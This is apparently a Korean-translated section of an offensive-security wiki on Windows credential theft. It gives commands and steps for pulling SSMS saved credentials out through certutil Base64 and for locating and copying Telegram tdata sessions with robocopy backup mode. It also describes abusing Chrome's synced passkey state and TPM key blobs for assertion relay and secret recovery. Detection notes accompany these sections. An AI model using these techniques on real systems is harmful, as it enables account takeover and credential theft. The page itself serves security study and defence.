운영 참고 사항:
- 인증 경로에서 헬퍼를 로드하려면 로컬 관리자/SYSTEM 권한이 필요합니다.
- 캡처된 자격 증명은 로그온이 발생할 때만 나타납니다(후킹 방식에 따라 대화형, RDP, 서비스 또는 네트워크 로그온).

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>SSMS 저장된 연결 자격 증명(sqlstudio.bin)

SQL Server Management Studio(SSMS)는 사용자별 `sqlstudio.bin` 파일에 저장된 연결 정보를 보관합니다. 전용 덤프 도구로 파일을 분석해 저장된 SQL 자격 증명을 복구할 수 있습니다. 명령 출력만 반환하는 셸에서는 파일을 Base64로 인코딩한 뒤 stdout에 출력하는 방식으로 파일을 빼내는 경우가 많습니다.<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

작업자 측에서 파일을 재구성한 다음 덤프 도구를 로컬에서 실행해 자격 증명을 복구합니다.

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Chrome DevTools Protocol을 통한 브라우저 세션 및 쿠키 탈취

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Telegram Desktop `tdata` 세션 탈취

Telegram Desktop은 **`tdata`** 디렉터리에 인증 및 계정 상태를 보관합니다. 복사한 세션은 호환되는 도구로 불러와 인증에 사용할 수 있으며, 해당 인증이 유효한 동안에는 계정 비밀번호 없이 로그인할 수 있습니다. 로컬 데이터 암호화가 활성화되어 있다면 탈취 도구에 암호 코드도 필요합니다. 인증된 세션을 통해 신원 정보, 대화 및 가입 메타데이터, 메시지, 다운로드 가능한 미디어에 접근할 수 있습니다.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>탐색 및 획득

설치형 및 포터블 레이아웃을 모두 검색합니다. Microsoft Store 패키지 이름은 다를 수 있으므로 `TelegramMessenge`가 포함된 패키지 디렉터리를 열거하고 해당 디렉터리의 `LocalCache\Roaming` 하위 트리를 확인합니다.<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

일반적인 읽기에 실패하고 프로세스 토큰에 **이미 포함되어 활성화된** `SeBackupPrivilege`가 있다면 백업 인식 액세스를 대안으로 사용할 수 있습니다. 이 방식은 해당 권한을 얻거나 프로세스 권한을 높여 주지는 않습니다. 필요한 토큰 권한이 있으면 `CreateFileW`에 `FILE_FLAG_BACKUP_SEMANTICS`를 지정해 백업/복원 의미 체계를 요청하고 파일 보안 검사를 우회할 수 있습니다. 하지만 이 플래그만으로는 호환되지 않는 공유 잠금을 무력화할 수 없습니다.<sup>[[10]](#references)[[11]](#references)</sup>

잠겨 있는 파일을 대상으로 작업할 때는 **볼륨 섀도 복사본**을 만들거나 읽습니다. ACL 때문에 접근이 차단된 파일에는 `robocopy /B`를 사용하면 백업 모드로 파일 및 디렉터리 ACL을 우회할 수 있습니다.<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

대역폭을 아끼려는 임플란트는 먼저 파일 경로 목록만 제출하고, 스냅샷 식별자와 C2에 이미 저장된 경로를 받은 다음, 누락된 파일만 업로드할 수 있습니다. 따라서 `tdata`를 재귀적으로 열거한 뒤 소량씩 전송하더라도 세션 탈취가 성공했을 수 있습니다.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>탐지 및 격리

Telegram이 아닌 프로세스의 `tdata` 재귀적 접근을 `SeBackupPrivilege` 활성화, 백업 의미 체계를 사용한 파일 열기, VSS 활동 또는 `/B`를 사용하는 자식 프로세스 `robocopy.exe`와 연관 지어 분석합니다. 또한 `%APPDATA%`와 `%LOCALAPPDATA%\Packages`를 빠르게 열거한 뒤 같은 프로세스에서 외부 연결이 발생하는지도 조사합니다. 침해 후에는 **설정 → 기기** (또는 **개인 정보 및 보안 → 활성 세션**)에서 인식할 수 없는 세션을 종료합니다. 2단계 인증을 활성화하는 것만으로는 이미 탈취된 인증이 취소되지 않습니다.<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Windows의 Chrome에서 패스키/WebAuthn 자격 증명 탈취

**피해자 사용자** 권한으로 Windows 호스트에서 코드를 실행할 수 있고 **Google 비밀번호 관리자와 동기화된 패스키를 사용하는 Chrome** 환경이라면, **관리자/SYSTEM 권한이 없어도** 패스키는 흥미로운 침해 후 공격 대상이 됩니다.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>흥미로운 로컬 아티팩트

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** 에는 프로토버프 형식으로 인코딩된 **`WebauthnCredentialSpecifics`** 레코드가 저장됩니다. 같은 사용자 권한으로 실행되는 프로세스는 동기화된 패스키의 **RP ID**, **사용자 이름**, **자격 증명 ID** 및 암호화된 개인 키 자료를 열거할 수 있습니다.<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** 에는 **`wrapped_identity_private_key`** 와 동기화된 자격 증명을 복구하는 데 사용되는 래핑된 비밀 값 등 로컬 기기 등록 상태가 저장됩니다.<sup>[[4]](#references)</sup>

빠른 1차 점검:

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>TPM에 바인딩된 키 블롭도 로컬 서명 오라클로 악용될 수 있습니다

브라우저가 TPM 기반 ID 키를 **`NCRYPT_OPAQUE_KEY_BLOB`** 으로 내보내 사용자 접근 가능 상태에 저장한다면, 악성코드는 원시 개인 키를 **추출할 필요가** 없습니다. 그저 같은 **컴퓨터**에서 해당 블롭을 다시 가져온 뒤, 로컬 TPM에 공격자가 제어하는 데이터의 서명을 요청하면 됩니다.<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

즉, **하드웨어 바인딩은 기기 외부로의 내보내기는 방지하지만, 침해된 엔드포인트에서 동일 사용자 권한으로 사용하는 것은 막지 못합니다**.

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>실제 악용 경로

1. **패스키/기기 ID 릴레이**<sup>[[4]](#references)</sup>
   - Chrome의 LevelDB에서 `WebauthnCredentialSpecifics`를 열거합니다.
   - 패스키 로그인을 시작하고 새로운 WebAuthn 챌린지를 획득합니다.
   - 탈취한 `wrapped_identity_private_key` 블롭을 피해자의 TPM에서 사용해 클라우드 인증자 요청 바인딩에 서명합니다.
   - 반환된 어설션을 릴레이 당사자에게 전달합니다.
   - RP가 `userVerification=preferred`를 허용하거나 **`UV=0`** 인 어설션을 거부하지 않는 경우 특히 유용합니다.
2. **UV 키 하이재킹 대기**<sup>[[4]](#references)</sup>
   - `passkey_enclave_state`를 삭제하거나 유효하게 서명된 `device/forget` 작업을 전송해 재온보딩을 강제합니다.
   - 온보딩 후 기기가 **`uv_key_pending`** 상태라면 공격자가 제어하는 UV 공개 키를 등록합니다.
   - 공급자가 새 UV 키의 증명 또는 보안 하드웨어 출처를 검증하지 않으면, 이후 공격자 키로 생성된 서명은 **`UV=1`** 로 처리됩니다.
3. **마스터 비밀 / SDS 복구 정보 탈취**<sup>[[4]](#references)</sup>
   - 복구 또는 재가입을 강제해 Chrome이 동기화된 패스키 마스터 비밀을 가져오도록 합니다.
   - `passkey_enclave_state`가 다시 생성되거나 수정되는지 감시한 다음, 평문 **보안 도메인 비밀(SDS)** 이 메모리에 존재하는 동안 Chrome 메모리를 덤프합니다.
   - 복구한 SDS를 사용해 모든 `WebauthnCredentialSpecifics` 레코드의 암호화된 필드를 복호화하고 이동 가능한 WebAuthn 개인 키를 복구합니다.

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>DFIR / 탐지 아이디어

- `passkey_enclave_state`의 **삭제/재생성**을 모니터링합니다.<sup>[[4]](#references)</sup>
- 브라우저가 아닌 프로세스가 Chrome의 **`Sync Data\LevelDB`** 에 비정상적으로 접근하면 경고를 발생시킵니다.
- **Chrome 메모리 덤프** 또는 의심스러운 프로세스 간 메모리 접근이 발생하면 경고를 발생시킵니다.
- **Google 비밀번호 관리자 복구 PIN**을 반복적으로 요구하거나 예상치 못한 재온보딩이 발생하는지 조사합니다.
- 동기화된 패스키에서는 WebAuthn **`signCount`** 가 일정하게 유지될 수 있어 유용하지 않은 경우가 많으므로, 기존의 복제 탐지 방식은 효과가 약하다는 점을 기억하세요.
## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Unit 42 – 고가치 분야를 겨냥한 수년간의 미탐지 작전 조사](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo: Word VBA 매크로 피싱(SMTP 경유) → hMailServer 자격 증명 복호화 → Veeam CVE-2023-27532를 통한 SYSTEM 권한 획득](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research – 잉크 드래곤 내부: 은밀한 공격 작전의 릴레이 네트워크와 내부 동작 공개](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – 패스키 탈취: 비밀번호 없는 인증의 새로운 공격 표면](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / CNG 키 저장소](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Windows 해킹: Microsoft 시스템 및 네트워크 공격](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Active Directory 데이터 저장소의 실제 작동 방식: NTDS.dit 내부 살펴보기(1부)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com - 원격 Lsass 덤프 암호](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho, Still 툴킷으로 사이버 스파이 활동 무기고 확장](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – CreateFileW 함수 및 `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – Robocopy `/B` 백업 모드](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [Telegram FAQ – 활성 세션 종료](https://telegram.org/faq)
- [14] [Microsoft Learn: 원격 자격 증명 보호 및 제한된 관리자](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn: 자격 증명 보호 및 관리](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz - 지원되는 입력 및 빠른 시작](https://github.com/nikaiw/VMkatz)
- [18] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 – QUIC 및 Covert: 동남아시아 정부를 노리는 새로운 HTTP/3 기반 RAT](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
